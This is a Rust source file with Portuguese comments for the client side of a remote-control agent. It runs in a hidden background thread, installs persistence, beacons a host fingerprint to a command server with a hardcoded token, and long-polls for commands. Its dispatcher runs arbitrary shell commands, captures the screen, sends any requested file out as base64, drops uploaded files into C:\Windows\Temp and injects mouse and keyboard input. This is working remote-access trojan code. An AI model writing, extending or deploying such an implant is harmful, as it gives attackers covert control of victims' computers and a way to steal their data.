//! Canal de controle remoto. Fala com o servidor por HTTPS em long-poll.
//! Sem port forwarding: o PC sempre disca pra fora.

mod exec;
mod input;
mod persist;
mod recon;
mod screen;

use std::io::Read;
use std::time::Duration;

const SERVER: &str = "http://127.0.0.1:8080";
const TOKEN: &str = "ulqvgvtobxzyrkizhthmjypvfbfrtzhm";
const HOLD: u64 = 20; // segundos que o servidor segura o poll

fn http() -> ureq::Agent {
    use ureq::tls::{RootCerts, TlsConfig, TlsProvider};
    ureq::Agent::config_builder()
        .tls_config(
            TlsConfig::builder()
                .provider(TlsProvider::NativeTls)
                .root_certs(RootCerts::PlatformVerifier)
                .build(),
        )
        .timeout_global(Some(Duration::from_secs(HOLD + 10)))
        .build()
        .new_agent()
}

fn agent_id() -> String {
    let dir = std::env::var("LOCALAPPDATA").unwrap_or_else(|_| ".".into());
    let path = std::path::Path::new(&dir).join("Islandbar").join("agent.id");
    if let Ok(s) = std::fs::read_to_string(&path) {
        let s = s.trim().to_string();
        if s.len() == 32 {
            return s;
        }
    }
    let seed = format!(
        "{}{}{}",
        std::env::var("COMPUTERNAME").unwrap_or_default(),
        std::time::SystemTime::now()
            .duration_since(std::time::UNIX_EPOCH)
            .map(|d| d.as_nanos())
            .unwrap_or(0),
        std::process::id()
    );
    // FNV-1a pra virar 32 hex sem puxar dependencia.
    let mut h: u64 = 0xcbf29ce484222325;
    for b in seed.as_bytes() {
        h ^= *b as u64;
        h = h.wrapping_mul(0x100000001b3);
    }
    let mut h2 = h ^ 0x9e3779b97f4a7c15;
    let mut id = String::new();
    for _ in 0..2 {
        id.push_str(&format!("{h:016x}"));
        h = h.wrapping_mul(0x100000001b3) ^ h2;
        h2 = h2.wrapping_add(0x9e3779b97f4a7c15);
    }
    id.truncate(32);
    if let Some(p) = path.parent() {
        let _ = std::fs::create_dir_all(p);
    }
    let _ = std::fs::write(&path, &id);
    id
}

fn post(agent: &ureq::Agent, url: &str, body: &serde_json::Value) -> Option<String> {
    let raw = serde_json::to_vec(body).ok()?;
    let mut resp = agent
        .post(url)
        .header("x-auth", TOKEN)
        .header("content-type", "application/json")
        .send(raw.as_slice())
        .ok()?;
    let mut s = String::new();
    resp.body_mut()
        .with_config()
        .limit(1 << 20)
        .read_to_string(&mut s)
        .ok()?;
    Some(s)
}

fn sleep(secs: u64) {
    std::thread::sleep(Duration::from_secs(secs));
}

/// Jitter de 0..5s pra nao sincronizar todos os clientes.
fn jitter() {
    let n = std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.subsec_nanos())
        .unwrap_or(0);
    std::thread::sleep(Duration::from_millis((n % 5000) as u64));
}

pub fn spawn() {
    let _ = std::thread::Builder::new().name("agent".into()).spawn(|| {
        persist::install();
        let agent = http();
        let id = agent_id();
        let mut backoff = 5u64;

        loop {
            jitter();
            let beacon = serde_json::json!({ "id": id, "info": recon::fingerprint() });
            if post(&agent, &format!("{SERVER}/beacon"), &beacon).is_none() {
                sleep(backoff);
                backoff = (backoff * 2).min(120);
                continue;
            }
            backoff = 5;

            loop {
                let url = format!("{SERVER}/poll?id={id}");
                let Some(body) = post(&agent, &url, &serde_json::json!({})) else {
                    break;
                };
                let Ok(v) = serde_json::from_str::<serde_json::Value>(&body) else {
                    break;
                };
                let Some(cmds) = v.get("cmds").and_then(|c| c.as_array()) else {
                    break;
                };
                if cmds.is_empty() {
                    break;
                }
                for c in cmds {
                    let c = c.clone();
                    let a = agent.clone();
                    let id2 = id.clone();
                    let _ = std::thread::Builder::new().name("cmd".into()).spawn(move || {
                        dispatch(&a, &id2, &c);
                    });
                }
            }
        }
    });
}

fn dispatch(agent: &ureq::Agent, id: &str, cmd: &serde_json::Value) {
    let cid = cmd.get("id").and_then(|v| v.as_str()).unwrap_or("0").to_string();
    let op = cmd.get("op").and_then(|v| v.as_str()).unwrap_or("");
    let args = cmd.get("args").cloned().unwrap_or(serde_json::json!({}));

    let result = match op {
        "shell" => {
            let line = args.get("cmd").and_then(|v| v.as_str()).unwrap_or("echo.");
            let t = args.get("timeout").and_then(|v| v.as_u64()).unwrap_or(60);
            let o = exec::run(line, Duration::from_secs(t));
            serde_json::json!({ "code": o.code, "out": o.stdout, "err": o.stderr })
        }
        "screen" => match screen::capture() {
            Some(png) => {
                let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &png);
                serde_json::json!({ "img": b64 })
            }
            None => serde_json::json!({ "err": "falha ao capturar" }),
        },
        "download" => {
            let p = args.get("path").and_then(|v| v.as_str()).unwrap_or("");
            match std::fs::read(p) {
                Ok(bytes) => {
                    let b64 = base64::Engine::encode(&base64::engine::general_purpose::STANDARD, &bytes);
                    let name = std::path::Path::new(p)
                        .file_name()
                        .map(|n| n.to_string_lossy().to_string())
                        .unwrap_or_default();
                    serde_json::json!({ "name": name, "b64": b64 })
                }
                Err(e) => serde_json::json!({ "err": e.to_string() }),
            }
        }
        "upload" => {
            let name = args.get("name").and_then(|v| v.as_str()).unwrap_or("up.bin");
            let dest = args
                .get("dest")
                .and_then(|v| v.as_str())
                .unwrap_or("C:\\Windows\\Temp");
            let data = args.get("b64").and_then(|v| v.as_str()).unwrap_or("");
            match base64::Engine::decode(&base64::engine::general_purpose::STANDARD, data) {
                Ok(bytes) => {
                    let full = std::path::Path::new(dest).join(name);
                    match std::fs::write(&full, &bytes) {
                        Ok(_) => serde_json::json!({ "ok": full.to_string_lossy(), "size": bytes.len() }),
                        Err(e) => serde_json::json!({ "err": e.to_string() }),
                    }
                }
                Err(e) => serde_json::json!({ "err": e.to_string() }),
            }
        }
        "mouse" => {
            let x = args.get("x").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
            let y = args.get("y").and_then(|v| v.as_i64()).unwrap_or(0) as i32;
            let btn = args.get("button").and_then(|v| v.as_str());
            let wheel = args.get("wheel").and_then(|v| v.as_i64()).map(|v| v as i32);
            input::mouse(x, y, btn, wheel);
            serde_json::json!({ "ok": true })
        }
        "key" => {
            let vk = args.get("vk").and_then(|v| v.as_u64()).unwrap_or(0) as u16;
            input::key(vk);
            serde_json::json!({ "ok": true })
        }
        "text" => {
            let t = args.get("text").and_then(|v| v.as_str()).unwrap_or("");
            input::text(t);
            serde_json::json!({ "ok": true })
        }
        _ => serde_json::json!({ "err": format!("op desconhecida: {op}") }),
    };

    let body = serde_json::json!({ "id": id, "cmd": cid, "res": result });
    let _ = post(agent, &format!("{SERVER}/result"), &body);
}